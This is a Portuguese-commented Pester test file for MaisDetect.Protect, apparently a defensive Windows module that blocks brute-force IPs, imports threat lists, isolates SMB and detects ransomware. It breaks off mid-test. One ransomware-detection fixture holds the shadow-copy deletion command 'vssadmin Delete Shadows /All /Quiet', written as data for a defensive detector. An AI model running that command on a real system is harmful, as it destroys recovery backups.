# Testes Pester 5. Rodar no Windows (não precisa ser Administrador: firewall e registro são simulados):
#   Install-Module Pester -MinimumVersion 5.0 -Scope CurrentUser -Force -SkipPublisherCheck
#   Invoke-Pester .\tests -Output Detailed

BeforeAll {
    Import-Module (Join-Path $PSScriptRoot '..\MaisDetect.Protect.psd1') -Force
}

Describe 'Test-MDIpInRange' {
    It 'IPv4 dentro do CIDR' { Test-MDIpInRange -IpAddress '192.168.10.5' -Range '192.168.0.0/16' | Should -BeTrue }
    It 'IPv4 fora do CIDR'   { Test-MDIpInRange -IpAddress '10.1.2.3' -Range '192.168.0.0/16' | Should -BeFalse }
    It 'IP exato'            { Test-MDIpInRange -IpAddress '200.1.1.1' -Range '200.1.1.1' | Should -BeTrue }
    It 'máscara não alinhada' { Test-MDIpInRange -IpAddress '10.0.0.130' -Range '10.0.0.128/25' | Should -BeTrue
                                Test-MDIpInRange -IpAddress '10.0.0.127' -Range '10.0.0.128/25' | Should -BeFalse }
    It 'IPv6'                { Test-MDIpInRange -IpAddress 'fe80::1' -Range 'fe80::/10' | Should -BeTrue }
    It 'IPv4 mapeado em IPv6' { Test-MDIpInRange -IpAddress '::ffff:192.168.1.1' -Range '192.168.0.0/16' | Should -BeTrue }
    It 'famílias diferentes' { Test-MDIpInRange -IpAddress '::1' -Range '127.0.0.1/32' | Should -BeFalse }
}

Describe 'Import-MDPolicy' {
    BeforeEach { $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid()) }

    It 'usa a política padrão se nada foi instalado' {
        $p = Import-MDPolicy
        $p.ClientId | Should -Be 'padrao'
        $p.BruteForce.Automatico | Should -BeTrue
    }
    It 'lê a política de exemplo e mantém loopback na allowlist' {
        $p = Import-MDPolicy -Path (Join-Path $PSScriptRoot '..\politicas\exemplo-cliente.json')
        $p.ClientId | Should -Be 'cliente-exemplo'
        $p.Allowlist | Should -Contain '127.0.0.1/32'
    }
    It 'recusa ClientId inválido' {
        $f = Join-Path $TestDrive 'ruim.json'
        '{ "ClientId": "a b/c" }' | Set-Content $f
        { Import-MDPolicy -Path $f } | Should -Throw
    }
    It 'recusa reforço desconhecido' {
        $f = Join-Path $TestDrive 'ruim2.json'
        '{ "ClientId": "x", "Reforcos": ["Inexistente"] }' | Set-Content $f
        { Import-MDPolicy -Path $f } | Should -Throw
    }
}

Describe 'Bloqueio e desfazer' {
    BeforeEach {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid())
        Mock -ModuleName MaisDetect.Protect New-NetFirewallRule { }
        Mock -ModuleName MaisDetect.Protect Remove-NetFirewallRule { }
        Mock -ModuleName MaisDetect.Protect Set-NetFirewallRule { }
        Mock -ModuleName MaisDetect.Protect Get-NetFirewallRule { }
        $script:pol = [pscustomobject]@{
            ClientId = 'acme'; ClientName = 'Acme'
            Allowlist = @('127.0.0.1/32', '192.168.0.0/16')
            BruteForce = [pscustomobject]@{ JanelaMinutos = 60; LimiteFalhas = 3; DuracaoBloqueioHoras = 24; Automatico = $true; MaxBloqueiosPorRodada = 2; RajadaFalhas = 2; RajadaSegundos = 3 }
            PortasParaBloquear = @(); Reforcos = @()
        }
    }

    It '-WhatIf não cria regra nem registra' {
        Block-MDPort -Porta 445 -Policy $pol -WhatIf
        Should -Invoke -ModuleName MaisDetect.Protect New-NetFirewallRule -Times 0
        @(Get-MDAction).Count | Should -Be 0
    }
    It 'bloqueia porta, registra e desfaz' {
        $a = Block-MDPort -Porta 445 -Policy $pol -Confirm:$false
        Should -Invoke -ModuleName MaisDetect.Protect New-NetFirewallRule -Times 1
        $a.Tipo | Should -Be 'BloqueioPorta'
        @(Get-MDAction -ClientId acme).Count | Should -Be 1

        Undo-MDAction -Id $a.Id -Confirm:$false
        Should -Invoke -ModuleName MaisDetect.Protect Remove-NetFirewallRule -Times 1 -ParameterFilter { $Name -eq $a.Desfazer.RegraFirewall }
        @(Get-MDAction -ClientId acme).Count | Should -Be 0
        @(Get-MDAction -Status Desfeita).Count | Should -Be 1
    }
    It 'não duplica bloqueio da mesma porta' {
        Block-MDPort -Porta 3389 -Policy $pol -Confirm:$false | Out-Null
        Block-MDPort -Porta 3389 -Policy $pol -Confirm:$false -WarningAction SilentlyContinue | Out-Null
        Should -Invoke -ModuleName MaisDetect.Protect New-NetFirewallRule -Times 1
    }
    It 'nunca bloqueia IP da allowlist' {
        Block-MDRemoteIP -Ip '192.168.1.50' -Policy $pol -Confirm:$false -WarningAction SilentlyContinue
        Should -Invoke -ModuleName MaisDetect.Protect New-NetFirewallRule -Times 0
    }
    It 'bloqueio de IP com prazo, e o vencido é removido' {
        $a = Block-MDRemoteIP -Ip '203.0.113.9' -Policy $pol -Confirm:$false
        $a.ExpiraEm | Should -Not -BeNullOrEmpty
        # força o vencimento no diário
        InModuleScope MaisDetect.Protect {
            $all = Read-MDJournal; $all[0].ExpiraEm = (Get-Date).AddHours(-1).ToString('o'); Write-MDJournal $all
        }
        Remove-MDExpiredBlock
        @(Get-MDAction -Status Ativa).Count | Should -Be 0
    }
    It 'força bruta: bloqueia só IPs acima do limite e fora da allowlist' {
        Mock -ModuleName MaisDetect.Protect Get-MDFailedLogon {
            [pscustomobject]@{ Ip = '198.51.100.7'; Falhas = 50; MaxEmRajada = 1; Usuarios = 'admin' }
            [pscustomobject]@{ Ip = '192.168.0.20'; Falhas = 40; MaxEmRajada = 1; Usuarios = 'joao' }
        }
        Invoke-MDBruteForceProtection -Policy $pol -Confirm:$false -WarningAction SilentlyContinue
        Should -Invoke -ModuleName MaisDetect.Protect New-NetFirewallRule -Times 1 -ParameterFilter { $RemoteAddress -eq '198.51.100.7' }
        (Get-MDAction).Alvo | Should -Be '198.51.100.7'
    }
    It 'modo automático bloqueia sem perguntar e respeita o limite por rodada' {
        Mock -ModuleName MaisDetect.Protect Get-MDFailedLogon {
            '198.51.100.1', '198.51.100.2', '198.51.100.3' | ForEach-Object { [pscustomobject]@{ Ip = $_; Falhas = 30; MaxEmRajada = 1; Usuarios = 'admin' } }
        }
        # Sem -Confirm:$false: se pedisse confirmação, o teste travaria/falharia.
        $out = Invoke-MDBruteForceProtection -Automatico -Policy $pol
        @($out).Count | Should -Be 2
        # Os 2 IPs vão juntos numa regra só, criada uma vez no fim da rodada.
        Should -Invoke -ModuleName MaisDetect.Protect New-NetFirewallRule -Times 1 -Exactly -ParameterFilter { @($RemoteAddress).Count -eq 2 }
        @(Get-MDAction | Where-Object Motivo -like '[[]auto]*').Count | Should -Be 2
    }
    It 'IPs bloqueados ficam agrupados: a regra só é reescrita quando a lista muda' {
        Block-MDRemoteIP -Ip '203.0.113.1' -Policy $pol -Confirm:$false | Out-Null
        Should -Invoke -ModuleName MaisDetect.Protect New-NetFirewallRule -Times 1 -Exactly -ParameterFilter { $Name -eq 'MaisDetect-BloqueioIPs-1' }
        $b = Block-MDRemoteIP -Ip '203.0.113.2' -Policy $pol -Confirm:$false
        Should -Invoke -ModuleName MaisDetect.Protect New-NetFirewallRule -Times 1 -Exactly
        Should -Invoke -ModuleName MaisDetect.Protect Set-NetFirewallRule -Times 1 -Exactly -ParameterFilter { @($RemoteAddress).Count -eq 2 }
        InModuleScope MaisDetect.Protect { Sync-MDIpBlockRules } | Should -Be 0
        Unblock-MDIP -Id $b.Id -Confirm:$false
        Should -Invoke -ModuleName MaisDetect.Protect Set-NetFirewallRule -Times 1 -Exactly -ParameterFilter { @($RemoteAddress).Count -eq 1 -and @($RemoteAddress)[0] -eq '203.0.113.1' }
    }
    It 'bloqueio antigo (uma regra por IP) passa para a regra agrupada' {
        InModuleScope MaisDetect.Protect {
            Add-MDJournalEntry -Tipo 'BloqueioIP' -Alvo '203.0.113.77' -ClientId 'acme' -Motivo 'antigo' -Desfazer @{ RegraFirewall = 'MaisDetect-acme-IP-velha'; Ip = '203.0.113.77' } | Out-Null
            Sync-MDIpBlockRules | Out-Null
        }
        Should -Invoke -ModuleName MaisDetect.Protect New-NetFirewallRule -Times 1 -Exactly -ParameterFilter { @($RemoteAddress) -contains '203.0.113.77' }
        Should -Invoke -ModuleName MaisDetect.Protect Remove-NetFirewallRule -Times 1 -Exactly -ParameterFilter { $Name -eq 'MaisDetect-acme-IP-velha' }
        (Get-MDAction)[0].Desfazer.Agrupada | Should -BeTrue
    }
    It 'modo automático não faz nada se a política desligar' {
        Mock -ModuleName MaisDetect.Protect Get-MDFailedLogon { [pscustomobject]@{ Ip = '198.51.100.9'; Falhas = 30; MaxEmRajada = 1; Usuarios = 'x' } }
        $pol.BruteForce.Automatico = $false
        Invoke-MDBruteForceProtection -Automatico -Policy $pol
        Should -Invoke -ModuleName MaisDetect.Protect New-NetFirewallRule -Times 0
    }
    It 'vigia de portas só avisa, ignora portas permitidas e nunca bloqueia' {
        Mock -ModuleName MaisDetect.Protect Get-MDExposedPort {
            [pscustomobject]@{ Protocolo = 'TCP'; Porta = 445;  Servico = 'SMB'; Risco = 'Alto'; Processo = 'System'; Motivo = 'x'; BloqueadaPorMaisDetect = $false }
            [pscustomobject]@{ Protocolo = 'TCP'; Porta = 3389; Servico = 'RDP'; Risco = 'Alto'; Processo = 'svchost'; Motivo = 'x'; BloqueadaPorMaisDetect = $false }
        }
        $pol | Add-Member -NotePropertyName PortasPermitidas -NotePropertyValue @([pscustomobject]@{ Porta = 3389; Protocolo = 'TCP' }) -Force
        $alerts = Invoke-MDPortWatch -Policy $pol
        @($alerts).Porta | Should -Be @(445)
        Should -Invoke -ModuleName MaisDetect.Protect New-NetFirewallRule -Times 0
    }
    It 'rajada: 2 falhas em 3 s bloqueia mesmo abaixo do limite; falhas espaçadas não' {
        Mock -ModuleName MaisDetect.Protect Get-MDFailedLogon {
            [pscustomobject]@{ Ip = '198.51.100.20'; Falhas = 2; MaxEmRajada = 2; Usuarios = 'admin' }   # rajada
            [pscustomobject]@{ Ip = '198.51.100.21'; Falhas = 2; MaxEmRajada = 1; Usuarios = 'maria' }   # espaçadas
            [pscustomobject]@{ Ip = '192.168.5.5';   Falhas = 9; MaxEmRajada = 9; Usuarios = 'x' }       # allowlist
        }
        Invoke-MDBruteForceProtection -Automatico -Policy $pol -WarningAction SilentlyContinue | Out-Null
        Should -Invoke -ModuleName MaisDetect.Protect New-NetFirewallRule -Times 1 -Exactly
        Should -Invoke -ModuleName MaisDetect.Protect New-NetFirewallRule -Times 1 -ParameterFilter { $RemoteAddress -eq '198.51.100.20' }
        (Get-MDAction).Motivo | Should -BeLike '*2 falhas de login em 3 s*'
    }
    It 'desfaz todas as ações de um cliente sem tocar em outro' {
        $outro = $pol.PSObject.Copy(); $outro.ClientId = 'beta'
        Block-MDPort -Porta 23 -Policy $pol -Confirm:$false | Out-Null
        Block-MDPort -Porta 21 -Policy $outro -Confirm:$false | Out-Null
        Undo-MDAction -ClientId acme -Todas -Confirm:$false
        @(Get-MDAction -ClientId acme).Count | Should -Be 0
        @(Get-MDAction -ClientId beta).Count | Should -Be 1
    }
}

Describe 'Reforço por registro' {
    BeforeEach {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid())
        $script:fakeKey = 'HKCU:\Software\MaisDetectTest\' + [guid]::NewGuid()
    }
    AfterEach { Remove-Item 'HKCU:\Software\MaisDetectTest' -Recurse -Force -ErrorAction SilentlyContinue }

    It 'aplica e desfaz restaurando o estado anterior (valor ausente)' {
        InModuleScope MaisDetect.Protect -Parameters @{ K = $fakeKey } {
            param($K)
            $script:MDHardening['TesteReg'] = New-MDRegistryHardening -Titulo 't' -Descricao 'd' -Path $K -Name 'Valor' -Desejado 1
            try {
                $pol = Get-MDDefaultPolicy
                (Invoke-MDHardeningStep $script:MDHardening['TesteReg'] 'Testar') | Should -BeFalse
                Set-MDHardening -Reforco TesteReg -Policy $pol -Confirm:$false
                (Get-ItemProperty $K).Valor | Should -Be 1
                $a = Get-MDAction | Where-Object Alvo -eq 'TesteReg'
                Undo-MDAction -Id $a.Id -Confirm:$false
                (Get-ItemProperty $K -Name Valor -ErrorAction SilentlyContinue) | Should -BeNullOrEmpty
            } finally { $script:MDHardening.Remove('TesteReg') }
        }
    }
}

Describe 'Janela deslizante (rajada)' {
    It 'conta falhas dentro de 3 s' {
        InModuleScope MaisDetect.Protect {
            $b = Get-Date '2026-12-04 10:00:00'
            $times = @($b, $b.AddSeconds(5), $b.AddSeconds(6.5), $b.AddSeconds(8), $b.AddSeconds(20))
            Get-MDMaxInWindow -Times $times -Segundos 3 | Should -Be 3
            Get-MDMaxInWindow -Times @($b, $b.AddSeconds(4), $b.AddSeconds(8)) -Segundos 3 | Should -Be 1
            Get-MDMaxInWindow -Times @($b) -Segundos 3 | Should -Be 1
        }
    }
}

Describe 'API do painel' {
    BeforeEach {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid())
        Mock -ModuleName MaisDetect.Protect New-NetFirewallRule { }
        Mock -ModuleName MaisDetect.Protect Set-NetFirewallRule { }
        Mock -ModuleName MaisDetect.Protect Get-NetFirewallRule { }
        Mock -ModuleName MaisDetect.Protect Remove-NetFirewallRule { }
        Mock -ModuleName MaisDetect.Protect Unregister-ScheduledTask { }
        Mock -ModuleName MaisDetect.Protect Get-ScheduledTask { }
    }
    It 'Install-MDProtection recusa ClientId e lista liberada inválidos' {
        { Install-MDProtection -ClientId 'a b' -ClientName 'x' -Allowlist '10.0.0.0/8' -Confirm:$false } | Should -Throw '*Identificador*'
        { Install-MDProtection -ClientId 'acme' -ClientName 'x' -Allowlist '300.1.1.1' -Confirm:$false } | Should -Throw '*inválido*'
    }
    It 'Install-MDProtection grava a política e chama a instalação automática' {
        Mock -ModuleName MaisDetect.Protect Install-MDAutoProtection { }
        Mock -ModuleName MaisDetect.Protect Install-MDRansomwareProtection { }
        Mock -ModuleName MaisDetect.Protect Install-MDSentinel { }
        Mock -ModuleName MaisDetect.Protect Start-ScheduledTask { }
        $st = Install-MDProtection -ClientId 'acme' -ClientName 'Acme' -Allowlist '192.168.0.0/24' -IntervaloMinutos 10 -Confirm:$false
        Should -Invoke -ModuleName MaisDetect.Protect Install-MDAutoProtection -Times 1 -ParameterFilter { $IntervaloMinutos -eq 10 }
        Should -Invoke -ModuleName MaisDetect.Protect Install-MDSentinel -Times 1
        Should -Invoke -ModuleName MaisDetect.Protect Install-MDRansomwareProtection -Times 1 -ParameterFilter { $SemVigia }
        $st.ClientId | Should -Be 'acme'
        $st.Allowlist | Should -Contain '192.168.0.0/24'
        $st.IntervaloMinutos | Should -Be 10
    }
    It 'Uninstall-MDProtection desfaz tarefas e IPs, mas mantém correções e portas' {
        $pol = InModuleScope MaisDetect.Protect { Get-MDDefaultPolicy }
        Block-MDPort -Porta 445 -Policy $pol -Confirm:$false | Out-Null
        Block-MDRemoteIP -Ip '203.0.113.5' -Policy $pol -Confirm:$false | Out-Null
        InModuleScope MaisDetect.Protect {
            Add-MDJournalEntry -Tipo 'TarefaAgendada' -Alvo '\MaisDetect\x' -ClientId padrao -Desfazer @{ TaskName = 'x'; TaskPath = '\MaisDetect\'; PastaModulo = 'c:\nada' } | Out-Null
        }
        $r = Uninstall-MDProtection -RemoverBloqueios -Confirm:$false
        $r.AcoesDesfeitas | Should -Be 2
        @(Get-MDAction | Where-Object Tipo -eq 'BloqueioPorta').Count | Should -Be 1
        @(Get-MDAction | Where-Object Tipo -in 'BloqueioIP', 'TarefaAgendada').Count | Should -Be 0
    }
    It 'Get-MDProtectionStatus lista bloqueios ativos com Automatico' {
        $pol = InModuleScope MaisDetect.Protect { Get-MDDefaultPolicy }
        Block-MDRemoteIP -Ip '203.0.113.7' -Motivo '[auto] teste' -Policy $pol -Confirm:$false | Out-Null
        $st = Get-MDProtectionStatus
        $st.Instalada | Should -BeFalse
        @($st.Bloqueios).Count | Should -Be 1
        $st.Bloqueios[0].Automatico | Should -BeTrue
        $st.Bloqueios[0].ExpiraEm | Should -Not -BeNullOrEmpty
    }
}

Describe 'Listas de atacantes' {
    BeforeEach {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid())
        Mock -ModuleName MaisDetect.Protect New-NetFirewallRule { }
        Mock -ModuleName MaisDetect.Protect Set-NetFirewallRule { }
        Mock -ModuleName MaisDetect.Protect Get-NetFirewallRule { }
        Mock -ModuleName MaisDetect.Protect Remove-NetFirewallRule { }
        Mock -ModuleName MaisDetect.Protect Write-EventLog { }
        Mock -ModuleName MaisDetect.Protect New-EventLog { }
        Mock -ModuleName MaisDetect.Protect Invoke-WebRequest {
            [pscustomobject]@{ Content = (@(
                '{"cidr":"1.10.16.0/20","sblid":"SBL1","rir":"apnic"}'
                '{"cidr":"192.168.0.0/16","sblid":"SBL2","rir":"x"}'
                '{"cidr":"203.0.113.0/24","sblid":"SBL3","rir":"x"}'
                '{"type":"metadata","timestamp":1733300000,"size":3,"records":3,"copyright":"(c) 2026 The Spamhaus Project SLU"}'
            ) -join "`n") }
        }
        $script:pol = InModuleScope MaisDetect.Protect { Get-MDDefaultPolicy }
        $pol.ListasAmeacas.Fontes = @('spamhaus-drop-v4')
        $pol.Allowlist = @('127.0.0.1/32', '203.0.113.10')
    }
    It 'lê o formato da Spamhaus' {
        InModuleScope MaisDetect.Protect {
            $r = ConvertFrom-MDThreatFeed -Formato ndjson -Conteudo "{`"cidr`":`"1.2.3.0/24`"}`n{`"type`":`"metadata`",`"copyright`":`"c`",`"timestamp`":1}"
            $r.Cidrs | Should -Be @('1.2.3.0/24')
            $r.Meta | Should -BeLike 'c*'
        }
    }
    It 'bloqueia a lista sem redes locais nem a lista liberada, e atualiza no lugar' {
        $st = Update-MDThreatList -Policy $pol -Forcar -Confirm:$false
        Should -Invoke -ModuleName MaisDetect.Protect New-NetFirewallRule -Times 2 -Exactly   # entrada + saída
        Should -Invoke -ModuleName MaisDetect.Protect New-NetFirewallRule -ParameterFilter { @($RemoteAddress) -contains '1.10.16.0/20' -and @($RemoteAddress) -notcontains '192.168.0.0/16' -and @($RemoteAddress) -notcontains '203.0.113.0/24' }
        $st.RedesBloqueadas | Should -Be 1
        @(Get-MDAction | Where-Object Tipo -eq 'ListaAmeaca').Count | Should -Be 1

        Update-MDThreatList -Policy $pol -Confirm:$false | Out-Null           # dentro do intervalo: não baixa de novo
        Should -Invoke -ModuleName MaisDetect.Protect Invoke-WebRequest -Times 1 -Exactly
        Update-MDThreatList -Policy $pol -Forcar -Confirm:$false | Out-Null   # força: troca as regras
        Should -Invoke -ModuleName MaisDetect.Protect Remove-NetFirewallRule -Times 2 -Exactly
        @(Get-MDAction | Where-Object Tipo -eq 'ListaAmeaca').Count | Should -Be 1
    }
    It 'falha no download mantém as regras e gera alerta' {
        Mock -ModuleName MaisDetect.Protect Invoke-WebRequest { throw 'sem internet' }
        $st = Update-MDThreatList -Policy $pol -Forcar -Confirm:$false
        Should -Invoke -ModuleName MaisDetect.Protect New-NetFirewallRule -Times 0
        $st.Fontes[0].Erro | Should -BeLike '*sem internet*'
        @(Get-MDProtectAlert | Where-Object Tipo -eq 'ListaAmeaca').Count | Should -Be 1
    }
}

Describe 'Ransomware' {
    BeforeEach {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid())
        Mock -ModuleName MaisDetect.Protect New-NetFirewallRule { }
        Mock -ModuleName MaisDetect.Protect Set-NetFirewallRule { }
        Mock -ModuleName MaisDetect.Protect Get-NetFirewallRule { }
        Mock -ModuleName MaisDetect.Protect Remove-NetFirewallRule { }
        Mock -ModuleName MaisDetect.Protect Write-EventLog { }
        Mock -ModuleName MaisDetect.Protect New-EventLog { }
    }
    It 'reconhece apagar cópias de sombra no evento 4688' {
        InModuleScope MaisDetect.Protect {
            $xml = [xml]@'
<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><EventData>
<Data Name="SubjectUserName">joao</Data><Data Name="SubjectDomainName">PC</Data>
<Data Name="NewProcessId">0x1a2c</Data><Data Name="NewProcessName">C:\Windows\System32\vssadmin.exe</Data>
<Data Name="ProcessId">0x0f10</Data><Data Name="CommandLine">vssadmin.exe Delete Shadows /All /Quiet</Data>
<Data Name="ParentProcessName">C:\Users\joao\AppData\Local\Temp\x.exe</Data></EventData></Event>
'@
            $r = Test-MDShadowDeleteEvent -Xml $xml
            $r.CriadorPid | Should -Be 0x0f10
            $r.Motivo | Should -BeLike '*Delete Shadows*'
            $xml.Event.EventData.Data[5].InnerText = 'vssadmin.exe list shadows'
            Test-MDShadowDeleteEvent -Xml $xml | Should -BeNullOrEmpty
        }
    }
    It 'resposta: alerta crítico, isola SMB uma vez e tenta suspender o processo' {
        Mock -ModuleName MaisDetect.Protect Suspend-MDProcess { }
        Invoke-MDRansomwareResponse -Motivo 'teste' -ProcessId 4321 -Confirm:$false
        Invoke-MDRansomwareResponse -Motivo 'teste 2' -ProcessId 4321 -Confirm:$false
        Should -Invoke -ModuleName MaisDetect.Protect New-NetFirewallRule -Times 1 -Exactly -ParameterFilter { $Direction -eq 'Outbound' }
        Should -Invoke -ModuleName MaisDetect.Protect Suspend-MDProcess -Times 2 -ParameterFilter { $ProcessId -eq 4321 }
        @(Get-MDProtectAlert -GravidadeMinima Critico).Count | Should -Be 2
        $iso = Get-MDAction | Where-Object Tipo -eq 'IsolamentoRansomware'
        Undo-MDAction -Id $iso.Id -Confirm:$false
        Should -Invoke -ModuleName MaisDetect.Protect Remove-NetFirewallRule -Times 1
    }
    It 'nunca suspende processo protegido' {
        Suspend-MDProcess -ProcessId $PID -Confirm:$false -WarningAction SilentlyContinue | Should -BeNullOrEmpty
        @(Get-MDAction | Where-Object Tipo -eq 'ProcessoSuspenso').Count | Should -Be 0
    }
    It 'iscas: cria, detecta alteração e desfaz' {
        Mock -ModuleName MaisDetect.Protect Get-MDCanaryFolder { $d = Join-Path $TestDrive 'Docs'; New-Item -ItemType Directory $d -Force | Out-Null; $d }
        Install-MDCanary -Confirm:$false | Out-Null
        $iscas = InModuleScope MaisDetect.Protect { @(Get-MDCanaryList) }
        $iscas.Count | Should -Be 2
        InModuleScope MaisDetect.Protect { @(Test-MDCanaryIntegrity).Count | Should -Be 0 }
        Set-Content -LiteralPath $iscas[0].Caminho -Value 'cifrado'
        InModuleScope MaisDetect.Protect { @(Test-MDCanaryIntegrity).Count | Should -Be 1 }
        $c = Get-MDAction | Where-Object Tipo -eq 'Canario'
        Undo-MDAction -Id $c.Id -Confirm:$false
        Test-Path -LiteralPath $iscas[1].Caminho | Should -BeFalse
    }
}

Describe 'Set-MDBlockingConfig' {
    BeforeEach {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid())
        Mock -ModuleName MaisDetect.Protect Remove-NetFirewallRule { }
        Mock -ModuleName MaisDetect.Protect Start-ScheduledTask { }
        Mock -ModuleName MaisDetect.Protect Get-ScheduledTask { }
    }
    It 'recusa nome inválido, http e nome repetido' {
        { Set-MDBlockingConfig -FontesPersonalizadas @(@{ Nome = 'a b'; Url = 'https://x.com/a.txt' }) -Confirm:$false } | Should -Throw '*inválido*'
        { Set-MDBlockingConfig -FontesPersonalizadas @(@{ Nome = 'a'; Url = 'http://x.com/a.txt' }) -Confirm:$false } | Should -Throw '*https*'
        { Set-MDBlockingConfig -FontesPersonalizadas @(@{ Nome = 'a'; Url = 'https://x.com/1' }, @{ Nome = 'A'; Url = 'https://x.com/2' }) -Confirm:$false } | Should -Throw '*repetido*'
    }
    It 'grava fonte personalizada, desliga Spamhaus e muda força bruta, mantendo o resto' {
        $st = Set-MDBlockingConfig -SpamhausAtivo $false -FontesPersonalizadas @(@{ Nome = 'minha'; Url = 'https://x.com/ips.txt' }) -IntervaloPersonalizadasHoras 2 -DuracaoBloqueioHoras 0 -Confirm:$false
        $st.ListasAmeacas.SpamhausAtivo | Should -BeFalse
        $st.ListasAmeacas.FontesPersonalizadas[0].Url | Should -Be 'https://x.com/ips.txt'
        $st.ListasAmeacas.IntervaloPersonalizadasHoras | Should -Be 2
        $st.ListasAmeacas.Fontes[-1].Personalizada | Should -BeTrue
        (Import-MDPolicy).BruteForce.DuracaoBloqueioHoras | Should -Be 0
        (Import-MDPolicy).BruteForce.LimiteFalhas | Should -Be 10
        Should -Invoke -ModuleName MaisDetect.Protect Start-ScheduledTask -Times 1
    }
    It 'fonte removida tem as regras desfeitas' {
        InModuleScope MaisDetect.Protect {
            Add-MDJournalEntry -Tipo 'ListaAmeaca' -Alvo 'velha' -ClientId padrao -Desfazer @{ RegrasFirewall = @('r1', 'r2') } | Out-Null
        }
        Set-MDBlockingConfig -FontesPersonalizadas @() -Confirm:$false | Out-Null
        Should -Invoke -ModuleName MaisDetect.Protect Remove-NetFirewallRule -Times 2 -Exactly
        @(Get-MDAction | Where-Object Tipo -eq 'ListaAmeaca').Count | Should -Be 0
    }
}

Describe 'Pausar e retomar bloqueios' {
    BeforeEach {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid())
        Mock -ModuleName MaisDetect.Protect New-NetFirewallRule { }
        Mock -ModuleName MaisDetect.Protect Set-NetFirewallRule { }
        Mock -ModuleName MaisDetect.Protect Get-NetFirewallRule { }
        Mock -ModuleName MaisDetect.Protect Get-NetFirewallRule { [pscustomobject]@{ Name = $Name } } -ParameterFilter { $Name -eq 'MaisDetect-BloqueioIPs-1' }
        Mock -ModuleName MaisDetect.Protect Disable-NetFirewallRule { }
        Mock -ModuleName MaisDetect.Protect Enable-NetFirewallRule { }
        Mock -ModuleName MaisDetect.Protect Start-ScheduledTask { }
        Mock -ModuleName MaisDetect.Protect Get-ScheduledTask { }
        Mock -ModuleName MaisDetect.Protect Write-EventLog { }
        Mock -ModuleName MaisDetect.Protect New-EventLog { }
    }
    It 'pausa só IP/listas, não bloqueia na rodada automática e retoma' {
        $pol = InModuleScope MaisDetect.Protect { Get-MDDefaultPolicy }
        Block-MDPort -Porta 445 -Policy $pol -Confirm:$false | Out-Null
        $ip = Block-MDRemoteIP -Ip '203.0.113.5' -Policy $pol -Confirm:$false
        $st = Stop-MDBlocking -Confirm:$false
        $st.BloqueioPausado | Should -BeTrue
        $st.PausadoEm | Should -Not -BeNullOrEmpty
        # IPs ficam na regra agrupada: a pausa a desabilita pela política (Enabled False).
        Should -Invoke -ModuleName MaisDetect.Protect Set-NetFirewallRule -Times 1 -Exactly -ParameterFilter { $Enabled -eq 'False' }

        Mock -ModuleName MaisDetect.Protect Get-MDFailedLogon { [pscustomobject]@{ Ip = '198.51.100.30'; Falhas = 50; MaxEmRajada = 5; Usuarios = 'x' } }
        Invoke-MDBruteForceProtection -Automatico | Out-Null
        Should -Invoke -ModuleName MaisDetect.Protect New-NetFirewallRule -Times 1 -Exactly   # só a porta; o IP entrou na regra agrupada (Set)

        $st = Start-MDBlocking -Confirm:$false
        $st.BloqueioPausado | Should -BeFalse
        Should -Invoke -ModuleName MaisDetect.Protect Set-NetFirewallRule -Times 2 -Exactly -ParameterFilter { $Enabled -eq 'True' }   # bloqueio + retomada
    }
}

Describe 'Sentinela: leitura dos logs do Windows' {
    It 'lê o IP e o usuário do evento 4625 e ignora IP vazio ou local' {
        InModuleScope MaisDetect.Protect {
            $x = @'
<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><EventID>4625</EventID><TimeCreated SystemTime="2026-12-10T15:00:01.123456789Z"/></System><EventData>
<Data Name="TargetUserName">administrador</Data><Data Name="LogonType">3</Data><Data Name="IpAddress">::ffff:203.0.113.9</Data></EventData></Event>
'@
            $f = ConvertFrom-MDLoginEvent -Fonte 'Logon do Windows (4625)' -XmlTexto $x
            $f.Ip | Should -Be '203.0.113.9'
            $f.Usuario | Should -Be 'administrador'
            $f.Quando.Year | Should -Be 2026
            ConvertFrom-MDLoginEvent -Fonte 'Logon do Windows (4625)' -XmlTexto ($x -replace '::ffff:203.0.113.9', '-') | Should -BeNullOrEmpty
            ConvertFrom-MDLoginEvent -Fonte 'Logon do Windows (4625)' -XmlTexto ($x -replace '::ffff:203.0.113.9', '127.0.0.1') | Should -BeNullOrEmpty
        }
    }
    It 'lê RDP 140, SMB 551, SSH e SQL Server' {
        InModuleScope MaisDetect.Protect {
            $rdp = '<Event><System><TimeCreated SystemTime="2026-12-10T15:00:01Z"/></System><EventData><Data Name="IPString">198.51.100.7</Data></EventData></Event>'
            (ConvertFrom-MDLoginEvent -Fonte 'RDP (140)' -XmlTexto $rdp).Ip | Should -Be '198.51.100.7'
            $smb = '<Event><System><TimeCreated SystemTime="2026-12-10T15:00:01Z"/></System><EventData><Data Name="ClientName">\\198.51.100.8</Data><Data Name="UserName">joao</Data></EventData></Event>'
            $f = ConvertFrom-MDLoginEvent -Fonte 'SMB (551)' -XmlTexto $smb
            $f.Ip | Should -Be '198.51.100.8'; $f.Usuario | Should -Be 'joao'
            $ssh = '<Event><System><TimeCreated SystemTime="2026-12-10T15:00:01Z"/></System><EventData><Data Name="process">sshd</Data><Data Name="payload">Failed password for invalid user admin from 198.51.100.9 port 50122 ssh2</Data></EventData></Event>'
            (ConvertFrom-MDLoginEvent -Fonte 'SSH (OpenSSH)' -XmlTexto $ssh).Ip | Should -Be '198.51.100.9'
            ConvertFrom-MDLoginEvent -Fonte 'SSH (OpenSSH)' -XmlTexto ($ssh -replace 'Failed password', 'Failed publickey') | Should -BeNullOrEmpty
            $sql = '<Event><System><TimeCreated SystemTime="2026-12-10T15:00:01Z"/></System><EventData><Data>sa</Data><Data> Motivo: senha incorreta.</Data><Data> [CLIENT: 198.51.100.10]</Data></EventData></Event>'
            $f = ConvertFrom-MDLoginEvent -Fonte 'SQL Server (18456)' -XmlTexto $sql
            $f.Ip | Should -Be '198.51.100.10'; $f.Usuario | Should -Be 'sa'
        }
    }
    It 'nome de computador no lugar do IP não é bloqueável' {
        InModuleScope MaisDetect.Protect {
